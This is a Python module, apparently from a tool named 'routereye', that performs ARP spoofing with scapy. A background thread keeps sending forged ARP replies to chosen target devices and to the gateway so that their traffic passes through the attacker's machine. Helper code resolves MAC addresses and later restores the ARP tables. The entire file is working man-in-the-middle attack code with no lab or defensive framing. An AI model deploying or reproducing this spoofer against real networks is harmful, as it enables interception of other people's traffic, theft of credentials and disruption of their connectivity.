
from __future__ import annotations

import threading
import time
import logging
from typing import Optional

from scapy.all import ARP, Ether, sendp, get_if_hwaddr, conf

from helpers import get_own_mac, lookup_vendor, fmt_mac

logger = logging.getLogger("routereye.mitm")

SPOOF_INTERVAL: float = 1.5
RESTORE_COUNT: int = 5



def _get_mac_for_ip(ip: str, iface: str) -> Optional[str]:
    from scapy.all import srp

    try:
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            iface=iface,
            timeout=2,
            verbose=False,
            retry=1,
        )
        if ans:
            return ans[0][1].hwsrc.lower()
    except Exception as exc:
        logger.debug("MAC resolution failed for %s: %s", ip, exc)
    return None



def _send_arp_poison(
    iface: str,
    target_ip: str,
    target_mac: str,
    spoof_ip: str,
    attacker_mac: str,
    count: int = 2,
) -> None:
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
        hwsrc=attacker_mac,
    )
    try:
        sendp(pkt, iface=iface, count=count, inter=0.05, verbose=False)
    except Exception as exc:
        logger.debug("ARP send error: %s", exc)


def _send_arp_restore(
    iface: str,
    target_ip: str,
    target_mac: str,
    real_ip: str,
    real_mac: str,
    count: int = RESTORE_COUNT,
) -> None:
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff", src=real_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=real_ip,
        hwsrc=real_mac,
    )
    try:
        sendp(pkt, iface=iface, count=count, inter=0.1, verbose=False)
    except Exception as exc:
        logger.debug("ARP restore error: %s", exc)



class ARPSpoofer:

    def __init__(
        self,
        iface: str,
        gateway_ip: str,
        gateway_mac: str,
        targets: dict[str, str],
        own_mac: str,
        on_status_cb=None,
    ) -> None:
        self.iface = iface
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac
        self.targets: dict[str, str] = dict(targets)
        self.own_mac = own_mac
        self._on_status = on_status_cb

        self._stop_event = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self.active = False
        self.packets_sent: int = 0


    def start(self) -> None:
        self._stop_event.clear()
        self._thread = threading.Thread(
            target=self._spoof_loop,
            name="arp-spoofer",
            daemon=True,
        )
        self._thread.start()
        self.active = True
        logger.info("ARP spoofer started for %d targets", len(self.targets))

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=10)
        self.active = False
        logger.info("ARP spoofer stopped")

    def restore_all(self) -> None:
        logger.info("Restoring ARP tables…")
        for target_ip, target_mac in self.targets.items():
            _send_arp_restore(
                iface=self.iface,
                target_ip=target_ip,
                target_mac=target_mac,
                real_ip=self.gateway_ip,
                real_mac=self.gateway_mac,
                count=RESTORE_COUNT,
            )
            _send_arp_restore(
                iface=self.iface,
                target_ip=self.gateway_ip,
                target_mac=self.gateway_mac,
                real_ip=target_ip,
                real_mac=target_mac,
                count=RESTORE_COUNT,
            )
        logger.info("ARP restore complete")

    def add_target(self, ip: str, mac: str) -> None:
        self.targets[ip] = mac


    def _spoof_loop(self) -> None:
        while not self._stop_event.is_set():
            sent = 0
            for target_ip, target_mac in list(self.targets.items()):
                _send_arp_poison(
                    iface=self.iface,
                    target_ip=target_ip,
                    target_mac=target_mac,
                    spoof_ip=self.gateway_ip,
                    attacker_mac=self.own_mac,
                )
                _send_arp_poison(
                    iface=self.iface,
                    target_ip=self.gateway_ip,
                    target_mac=self.gateway_mac,
                    spoof_ip=target_ip,
                    attacker_mac=self.own_mac,
                )
                sent += 2

            self.packets_sent += sent
            if self._on_status:
                self._on_status(
                    f"Spoofing {len(self.targets)} device(s) | "
                    f"{self.packets_sent} ARP pkts sent"
                )
            self._stop_event.wait(timeout=SPOOF_INTERVAL)
